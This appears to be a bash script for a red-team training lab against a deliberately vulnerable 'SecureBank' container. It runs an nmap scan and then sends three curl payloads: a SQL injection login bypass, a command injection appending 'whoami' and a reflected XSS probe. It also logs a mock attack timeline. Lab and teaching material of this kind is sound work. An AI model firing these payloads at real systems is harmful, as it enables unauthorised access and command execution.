#!/bin/bash
echo "=== SecureBank Red Team Exercise ==="
echo ""

# Wait for services to be ready
echo "[*] Waiting for services to start..."
sleep 10

# Test connectivity
echo "[*] Testing connectivity to vulnerable app..."
ping -c 2 securebank-app

# Reconnaissance with Nmap
echo "[*] Running reconnaissance scan..."
nmap -sV -p 80,443,5000,8080 securebank-app

# SQL Injection attack
echo "[*] Testing SQL Injection vulnerability..."
echo "Testing: http://securebank-app:5000/login"
curl -X POST http://securebank-app:5000/login \
  -d "username=admin' OR '1'='1&password=anything" \
  -H "Content-Type: application/x-www-form-urlencoded"

echo ""
echo "[*] Testing Command Injection..."
curl "http://securebank-app:5000/accounts?id=1;whoami"

echo ""
echo "[*] Testing XSS vulnerability..."
curl "http://securebank-app:5000/search?q=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E"

echo ""
echo "[*] Creating forensic evidence..."
echo "Attack executed at: $(date)" > /evidence/attack_timeline.txt
echo "Attacker IP: 172.16.0.100" >> /evidence/attack_timeline.txt
echo "Target: securebank-app" >> /evidence/attack_timeline.txt

echo ""
echo "=== Red team exercise complete ==="
